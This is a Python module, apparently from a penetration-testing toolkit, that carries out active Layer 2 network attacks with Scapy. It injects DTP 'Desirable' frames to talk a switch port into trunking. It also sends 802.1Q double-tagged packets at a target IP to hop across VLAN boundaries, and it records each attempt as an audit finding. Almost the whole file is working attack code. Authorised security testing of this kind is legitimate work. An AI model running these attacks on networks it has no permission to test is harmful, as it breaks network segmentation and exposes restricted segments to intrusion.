"""
src/red_audit/scanners/vlan_hop.py - Active Layer 2 VLAN Hopping & DTP Spoofing
Optimized for: Raspberry Pi 5 | 16GB RAM
"""

__version__ = "1.0.0"

import logging
import os
import random
import time
from concurrent.futures import ThreadPoolExecutor
from typing import Any

from scapy.config import conf
from scapy.layers.inet import ICMP, IP
from scapy.layers.l2 import Dot1Q, Dot3, Ether
from scapy.sendrecv import sendp

from red_audit.registry import registry
from red_audit.utils.logger import log

logging.getLogger("scapy.runtime").setLevel(logging.ERROR)

class HardwareException(Exception):
    def __init__(self, message: str, interface: str, pin: str | None = None):
        super().__init__(message)
        self.interface = interface
        self.pin = pin

class PermissionException(Exception):
    def __init__(self, message: str, required_privilege: str):
        super().__init__(message)
        self.required_privilege = required_privilege

DESIRABLE = 3
try:
    from scapy.all import load_contrib
    load_contrib("dtp")
    from scapy.contrib.dtp import DTP, DTPType
    DESIRABLE = getattr(DTPType, 'DESIRABLE', 3)
    dtp_available = True
except Exception as e:
    log.warning(f"[!] DTP contrib failed to load: {e}")
    dtp_available = False

conf.verb = getattr(registry, 'hardware_config', {}).get("scapy_verb", 0)

class VlanHopper:
    """
    Injects DTP frames to attempt switch trunk negotiation.
    Returns a list of findings (to maintain consistency with other scanners).
    """

    def __init__(self, interface: str, target_ip: str = "", target_vlans: list[int] | None = None, config: dict[str, Any] | None = None) -> None:
        """
        Constructor pulls configuration from registry.
        """

        self.interface = interface
        self.target_ip = target_ip
        self.target_vlans = target_vlans or []

        actual_config = config or {}
        registry_defaults = getattr(registry, 'vlan_hop_defaults', {})
        self.dtp_mac = actual_config.get("dtp_mac") or registry_defaults.get("dtp_mac", "01:00:0c:cc:cc:cc")

    def _check_permissions(self) -> None:
        if os.geteuid() != 0:
            raise PermissionException("DTP injection requires root (sudo).", "CAP_NET_RAW/Root")

    def attack_dtp_spoofing(self, frame_count: int) -> list[dict[str, Any]]:
        """
        Injects DTP frames to attempt switch trunk negotiation.
        Returns a list of findings (to maintain consistency with other scanners).
        """

        all_findings: list[dict[str, Any]] = []

        try:
            self._check_permissions()
            if not dtp_available:
                raise HardwareException(
                    "DTP contrib module not loaded in Scapy.",
                    interface=self.interface
                )

            log.info(f"[*] Attempting active DTP Switch Spoofing on {self.interface}...")

            dtp_frame = Dot3(dst=self.dtp_mac) / DTP(type=DESIRABLE)

            for _ in range(frame_count):
                sendp(dtp_frame, iface=self.interface, verbose=conf.verb)
                time.sleep(random.uniform(0.05, 0.15))

            log.info("[+] DTP Desirable frames successfully injected.")
            all_findings.append({
                "title": "Active DTP Switch Spoofing Attempt",
                "description": "Injected DTP 'Desirable' frames into the network jack...",
                "severity": "High",
                "module": "vlan_hop",
                "category": "Network Infrastructure",
                "affected_object": f"Local Switch Port ({self.interface})",
                "evidence": f"Injected {frame_count}x DTP frames (0x03 Desirable) to {self.dtp_mac}",
                "mitre_attack_id": "T1090",
                "mitre_attack_name": "Proxy: Connection Proxy",
                "raw_data": {"interface": self.interface, "attack": "dtp_desirable_injection"}
            })

        except PermissionException as e:
            log.error(f"[-] Permission denied: {e}")
            all_findings.append({
                "title": "Permission Denied",
                "description": f"DTP injection requires elevated privileges ({e.required_privilege}).",
                "severity": "Critical",
                "module": "vlan_hop",
                "category": "Access Control",
                "affected_object": self.interface,
                "evidence": f"User ID: {os.geteuid()}",
                "raw_data": {"error": str(e), "required_privilege": e.required_privilege}
            })
        except HardwareException as e:
            log.error(f"[-] Hardware error: {e}")
            all_findings.append({
                "title": "Hardware Error",
                "description": f"Failed to inject DTP frames: {e}",
                "severity": "High",
                "module": "vlan_hop",
                "category": "Network Infrastructure",
                "affected_object": self.interface,
                "evidence": f"Interface: {e.interface}, Pin: {e.pin if e.pin else 'N/A'}",
                "raw_data": {"error": str(e), "interface": e.interface, "pin": e.pin}
            })
        except Exception as e:
            log.error(f"[-] Unexpected error during DTP injection: {type(e).__name__}: {str(e)}")

        return all_findings

    def _inject_single_tag(self, vlan_id: int) -> None:
        """
        Helper for concurrent double-tagging.
        """

        packet = Ether(dst="ff:ff:ff:ff:ff:ff") / Dot1Q(vlan=1) / Dot1Q(vlan=vlan_id) / IP(dst=self.target_ip) / ICMP()
        sendp(packet, iface=self.interface, verbose=conf.verb)

    def attack_double_tagging(self) -> list[dict[str, Any]]:
        """
        Performs 802.1Q double-tagging using a ThreadPoolExecutor for ARMv8 multi-core utilization.
        """

        all_findings: list[dict[str, Any]] = []

        if not self.target_ip or not self.target_vlans:
            log.warning("[!] Double Tagging requires target IP and VLAN IDs. Skipping.")
            return all_findings

        try:
            self._check_permissions()
            log.info(f"[*] Attempting 802.1Q Double Tagging against {self.target_ip} (Concurrent)...")

            with ThreadPoolExecutor(max_workers=min(len(self.target_vlans), 10)) as executor:
                executor.map(self._inject_single_tag, self.target_vlans)

            log.info(f"[+] Double-tagging injection sent for VLANs: {self.target_vlans}")

            all_findings.append({
                "title": "802.1Q Double-Tagging Injection",
                "description": f"Attempted to bypass VLAN boundary using double-tagged ICMP frame for VLAN {self.target_vlans}.",
                "severity": "High",
                "module": "vlan_hop",
                "category": "Network Infrastructure",
                "affected_object": self.target_ip,
                "evidence": f"Sent tagged packets targeting VLANs: {self.target_vlans}",
                "mitre_attack_id": "T1046",
                "mitre_attack_name": "Network Service Discovery",
                "raw_data": {"target_ip": self.target_ip, "vlans": self.target_vlans}
            })

        except (PermissionException, HardwareException) as e:
            log.error(f"[-] Error during double-tagging: {e}")
            all_findings.append({
                "title": f"{type(e).__name__}",
                "description": str(e),
                "severity": "High",
                "module": "vlan_hop",
                "category": "Network Infrastructure",
                "affected_object": self.target_ip,
                "evidence": f"Error: {type(e).__name__}",
                "raw_data": {"error": str(e)}
            })
        except Exception as e:
            log.error(f"[-] Unexpected error during double-tagging: {type(e).__name__}: {str(e)}")

        return all_findings

def run_vlan_scan(interface: str, target_ip: str = "", target_vlans: list[int] | None = None, config: dict[str, Any] | None = None) -> list[dict[str, Any]]:
    """
    Wrapper to run the aggressive Layer 2 attacks.
    Returns a list instead of a dict to maintain consistency with all other scanner modules in the Project Workspace.
    """

    all_findings: list[dict[str, Any]] = []
    hopper = VlanHopper(interface=interface, target_ip=target_ip, target_vlans=target_vlans, config=config or {})

    dtp_results = hopper.attack_dtp_spoofing(frame_count=len(target_vlans) if target_vlans else 3)
    if dtp_results:
        all_findings.extend(dtp_results)

    if target_ip:
        tag_results = hopper.attack_double_tagging()
        if tag_results:
            all_findings.extend(tag_results)

    return all_findings

# --- Factory Function for Worker Creation ---

def create_vlan_hopper(interface: str, target_ip: str = "", target_vlans: list[int] | None = None, config: dict[str, Any] | None = None) -> VlanHopper:
    """
    Factory function for creating VlanHopper worker.
    """

    return VlanHopper(
        interface=interface,
        target_ip=target_ip,
        target_vlans=target_vlans,
        config=config or {}
    )
